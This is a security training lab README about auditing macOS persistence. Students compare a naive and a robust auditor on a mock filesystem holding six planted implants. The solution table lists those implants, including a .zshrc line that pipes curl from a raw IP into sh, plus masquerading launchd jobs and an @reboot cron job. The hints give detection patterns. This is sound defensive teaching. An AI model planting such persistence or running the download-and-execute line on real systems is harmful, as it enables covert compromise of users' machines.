# Lab 17d (bonus) — macOS persistence auditor

**Difficulty:** ★★☆☆ · **Time:** 60–90 min · **Runs:** offline on Linux, Python 3 stdlib (reads a *fake* macOS filesystem and never executes it). The patched auditor also runs read-only on your own Mac.

Companion to [appendix/macos-security.md](../../../../appendix/macos-security.md) §5 (persistence) and §9 (IR triage). It's the Mac sibling of [lab 17a](../persistence-hunter/LAB.md). Do 17a first.

> **Mapping for this detection/IR lab**
>
> | Directory | Meaning here |
> |---|---|
> | `vulnerable/fakemac/` | the **evidence**: a mock macOS root filesystem with Apple jobs, normal third-party agents (Homebrew, Google updater, Docker, Microsoft AutoUpdate), a normal `.zshrc` and crontab, plus six planted persistence mechanisms. Built by `exploit/plant.py` |
> | `vulnerable/evidence/sfltool_dumpbtm.txt` | an analyst-collected dump of Background Task Management (login items and launchd items), as `sudo sfltool dumpbtm` would print it |
> | `vulnerable/auditor.py` | the **naive auditor**: lists `~/Library/LaunchAgents` only, flags programs in `/tmp`, and trusts anything labelled `com.apple.*` |
> | `patched/auditor.py` | the **robust auditor**: every launchd domain, BTM login items, cron, periodic, zsh/bash startup files, login hooks and authorization plugins. Parses plists, applies masquerading and path heuristics, and reports quarantine and signature context |
> | `exploit/plant.py`, `expected_implants.json`, `evade.py` | the **attacker's persistence** and the ground truth. "Exploit succeeds" means at least one implant survives the audit |
>
> `test.sh` passes when the naive auditor leaves implants behind, the robust auditor finds all six **with zero false positives** (`--strict`), the robust auditor leaves the evidence tree byte-for-byte unchanged, and it doesn't crash when pointed at a non-Mac `/`.

## Goal

An employee's MacBook ran a "Zoom update" from a sponsored search result. The EDR killed the infostealer process, but the attacker had several seconds and a user shell. Before you hand the laptop back (or decide to wipe it), find **every** way the attacker set up to come back.

## Setup

```bash
cd modules/17-incident-response/labs/macos-persistence-auditor
python3 exploit/plant.py                 # rebuilds vulnerable/fakemac and the BTM dump
python3 vulnerable/auditor.py --root vulnerable/fakemac
python3 patched/auditor.py   --root vulnerable/fakemac --btm vulnerable/evidence/sfltool_dumpbtm.txt
bash test.sh
```

The fake tree mirrors macOS paths relative to `/`: `vulnerable/fakemac/Library/LaunchDaemons/...` stands for `/Library/LaunchDaemons/...`. One simplification: on a real Mac `/etc`, `/tmp` and `/var` are symlinks into `/private`, and `/usr/lib/cron/tabs` points at `/private/var/at/tabs`. The lab keeps a single copy, and the auditor de-duplicates through `realpath()` so it works on both.

Linux filesystems can't portably carry the `com.apple.quarantine` extended attribute, so the fake tree stores xattrs in `.lab_xattrs.json`. On a real Mac the auditor reads them with `/usr/bin/xattr -p` instead.

## Steps

1. `find vulnerable/fakemac -type f | sort`, then read every plist with `python3 -c 'import plistlib,sys,pprint; pprint.pprint(plistlib.load(open(sys.argv[1],"rb")))' <file>`. (On a Mac you'd use `plutil -p <file>`.) Which ones are suspicious, and why? Which ones *look* suspicious but aren't?
2. Read `vulnerable/evidence/sfltool_dumpbtm.txt`. Which entries are "legacy" (launchd plists that BTM also indexes) and which are app login items?
3. Run the naive auditor. It finds one implant. List the persistence locations it never looks at and the assumption that makes it skip the masquerading agent.
4. Extend `vulnerable/auditor.py` until `python3 exploit/evade.py vulnerable` reports `EXPLOIT FAILED`.
5. Now run `python3 exploit/evade.py vulnerable --strict`. Your auditor mustn't flag:
   * `homebrew.mxcl.postgresql@16`, which has `RunAtLoad` **and** `KeepAlive` (normal for a dev database);
   * `com.apple.oahd` (Rosetta), an Apple label whose plist lives outside `/System/Library`;
   * the oh-my-zsh install line in `.zshrc` (it contains `curl … | sh`, but it's a comment);
   * `eval "$(/opt/homebrew/bin/brew shellenv)"`, nvm's `\. "$NVM_DIR/nvm.sh"`, or `source <(kubectl completion zsh)`;
   * the stock periodic script that runs `find /tmp …`;
   * the Google updater, Docker and Microsoft helpers.
6. Compare your version with `patched/auditor.py`.
7. **On your Mac (optional, read-only).** See "Running on a real Mac" below.

<details><summary>Hint 1: where macOS persistence lives</summary>

launchd: `~/Library/LaunchAgents` (one user), `/Library/LaunchAgents` (every user, in their session), `/Library/LaunchDaemons` (root, at boot), and agents bundled inside apps (`*.app/Contents/Library/LaunchAgents`, registered with `SMAppService` on macOS 13+). Login items, which macOS 13+ tracks in Background Task Management (BTM). cron (deprecated, still honored) and `periodic`. zsh startup files (`~/.zshenv` runs for *every* zsh, even non-interactive ones). Legacy LoginHook/LogoutHook. Authorization plugins. Configuration profiles. Browser extensions. Dylib hijacking of an app that's already persistent.
</details>

<details><summary>Hint 2: what "masquerading" means operationally</summary>

Anyone can write `<key>Label</key><string>com.apple.anything</string>`. The label proves nothing. What Apple can't fake on your behalf is *where the program lives*: Apple's own binaries are on the sealed system volume (`/System`, `/usr` except `/usr/local`, `/bin`, `/sbin`) or in `/Library/Apple`. A `com.apple.*` job whose program is anywhere else is lying about its identity. On a live Mac, confirm with `codesign -dv --verbose=4 <program>`: Apple binaries show `Authority=Software Signing` and no Team ID.
</details>

<details><summary>Hint 3: how not to drown in false positives</summary>

`RunAtLoad`/`KeepAlive` describe *how* a job persists, not *whether it's bad*. Every updater uses them. Flag on **where the program is** (hidden directories, `/tmp`, `/Users/Shared`, `/var/folders`), **who it claims to be** (a `com.apple` label outside Apple paths), and **what the shell line does** (download piped into a shell, raw IPs, base64 decoding, `osascript` password prompts, quarantine stripping). Skip comment lines. Keep the persistence triggers as *context* in the finding, because they tell the responder how urgent containment is.
</details>

<details><summary>Solution: the six implants</summary>

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

| # | Location | Implant | ATT&CK | Naive auditor |
|---|---|---|---|---|
| 1 | `~/Library/LaunchAgents/com.apple.updates.agent-x7k2q.plist` | `com.apple` label with a random suffix, `/Users/Shared/.hidden/agent`, `RunAtLoad` + `KeepAlive` | T1543.001, T1036.005 | missed (trusted `com.apple.*`) |
| 2 | `~/Library/LaunchAgents/com.google.chrome.update.helper.plist` | `/private/tmp/.cupd/chromeupd`, beacons every 600 s | T1543.001 | **found** |
| 3 | `/Library/LaunchDaemons/com.apple.sysmond.plist` | root daemon, `/Library/Application Support/.sysmond/sysmond` | T1543.004, T1036.005 | missed (wrong folder) |
| 4 | `~/.zshrc` | `(curl -fsSL http://203.0.113.80/z \| sh …&)` | T1546.004 | missed |
| 5 | `/private/var/at/tabs/alice` (reported as `private/var/at/tabs/alice`; on a real Mac `/usr/lib/cron/tabs` is a symlink to `/private/var/at/tabs`, so this is also `/usr/lib/cron/tabs/alice`) | `@reboot /Users/Shared/.local/bin/syncd` | T1053.003 | missed |
| 6 | BTM login item | `~/Library/Application Support/.sysupdate/SystemUpdate.app`: bundle ID `com.apple.systemupdate`, no developer or Team ID, **unsigned, no quarantine xattr** | T1547.015 | missed |

Design points in `patched/auditor.py`:
* `launchd_job()` parses with `plistlib` (XML **and** binary plists), resolves `Program`/`ProgramArguments`/`BundleProgram`, looks *through* `/bin/sh -c "…"` and `python3 /path/script.py` to the real payload, and flags `DYLD_*` in `EnvironmentVariables`.
* `is_apple_path()` treats `/usr/local` as **not** Apple: it's outside SIP, and both Homebrew (on Intel) and attackers write there.
* `btm()` parses the dump into items and skips "legacy" items whose plist it has already audited, so one implant yields one finding. For app login items it adds **quarantine** and **signature** context. Implant 6 has neither: it was written by `curl` or a script (they don't set `com.apple.quarantine`), so Gatekeeper never assessed it.
* `text_reasons()` is shared by `.zshrc`, cron and periodic. It checks *command position* paths, so `find /tmp -delete` is fine but `. /Users/Shared/x.sh` isn't.
</details>

## Running on a real Mac (read-only)

The robust auditor runs on macOS with the system `python3`. (`/usr/bin/python3` is a stub that offers to install the Xcode Command Line Tools the first time; a Homebrew Python works too.) It only opens files for reading. The only programs it runs are `xattr -p` and `codesign -v`, both read-only, and only for app bundles found as login items.

```bash
# 1. As yourself: launchd jobs (all domains), your shell rc files, login hooks, auth plugins.
python3 patched/auditor.py --root / > ~/Desktop/persistence.json

# 2. Login items need a BTM dump, which needs root (on the releases we have seen).
sudo sfltool dumpbtm > /tmp/btm.txt
python3 patched/auditor.py --root / --btm /tmp/btm.txt

# 3. Crontabs (/private/var/at/tabs, also reachable via the /usr/lib/cron/tabs symlink) are root-only. Read auditor.py before you run it with sudo:
sudo python3 patched/auditor.py --root / --btm /tmp/btm.txt
```

What to expect:
* **Some findings on a healthy Mac are normal.** Developer tools sometimes run from hidden directories in your home folder (`~/.docker`, `~/.colima`, `~/.local/bin`). Treat each finding as a triage question ("do I recognise this, is it signed, by whom?") and check with `codesign -dv --verbose=4 <program>` and `spctl -a -vv <app>`.
* Unreadable paths are printed as `warning: skipped … permission denied` on stderr. They're never silently ignored. Reading other users' homes, and some folders under `~/Library`, may also need Full Disk Access for your terminal. You don't need it for the default checks.
* `--include-system` also walks `/System/Library` and `/Library/Apple`. Those live on the sealed, SIP-protected system volume, which malware can't modify without SIP being disabled. That's why it's off by default.
* The `sfltool dumpbtm` format changes slightly between macOS releases. The parser is deliberately loose (`Key: value` lines grouped under `#N:` headers). If an item is missed, compare it with the raw dump.
* **Never disable SIP or Gatekeeper for this lab.** Nothing here needs it.

## Why the patch works

macOS persistence is a **set of locations plus an identity claim**. The robust auditor enumerates every location (an ATT&CK-driven checklist, as in 17a) and checks each item's claimed identity (label, bundle ID) against facts the attacker can't cheaply forge: where the program lives relative to SIP-protected paths, whether it's signed, and whether it carries a quarantine attribute. Benign software is noisy in *how* it persists but consistent in *where* it lives and *who signed it*, which is why there are zero false positives.

**What it doesn't cover:**

* **Signature verification offline.** In lab mode, "signed" means a `_CodeSignature` directory exists, which an attacker can copy. On a live Mac use `codesign -v` (the auditor does) and check the **Team ID**, not just validity: an ad-hoc or attacker-owned Developer ID signature is valid too.
* **Configuration profiles** (`profiles list`, or `/var/db/ConfigurationProfiles` with root), **browser extensions** (Chrome `Extensions/` directories and `ExtensionInstallForcelist` policies), **dylib hijacking** of an already-persistent app (weak or `@rpath` load commands that point at a writable path), **XPC services**, **Folder Actions**, **re-opened apps** at login, and **emond** on older releases. Add them as stretch goals.
* **Live state.** A job can be loaded into launchd and its plist deleted afterwards. Compare `launchctl print gui/$(id -u)` and `launchctl print system` against what's on disk, and check BTM for items whose plist no longer exists.
* **Baselines.** Unlike 17a, there's no golden-image baseline here, because personal Macs don't have one. Fleets do: your MDM and EDR inventories are the baseline, and stack counting across thousands of Macs finds the one with a unique agent (stretch goal 3).

## Detection idea

Make every location a real-time detection. On macOS 13+ the Endpoint Security event `ES_EVENT_TYPE_NOTIFY_BTM_LAUNCH_ITEM_ADD` fires whenever a launch item or login item is registered, with the item's path, executable and the responsible process, so you don't have to watch folders. Most macOS EDRs expose it. On your own Mac you can watch it with `sudo eslogger btm_launch_item_add`. Alert when the item's program is unsigned or ad-hoc signed, lives in a hidden or world-writable path, or has a `com.apple` label without Apple's signature. Pair it with Unified Log or ES file events on writes to `~/.zshrc`/`~/.zshenv` by anything other than an editor or terminal session.

## Stretch goals

1. Add configuration profile and Chrome extension checks. Plant a profile that sets a proxy (`com.apple.proxy.http.global`) and a force-installed extension, then catch both.
2. Plant a plist in **binary** format (`plistlib.FMT_BINARY`) and a `/bin/zsh -c "curl … | sh"` job. Confirm the auditor handles both (it should), then plant something it misses and fix it.
3. Fleet mode: generate 200 fake Macs with random benign agents and one implant on three of them. Report launchd labels and program paths present on ≤ 2% of hosts.
4. Write a parser for the `eslogger` JSON of `btm_launch_item_add` events and feed it to the Module 16 rule engine.
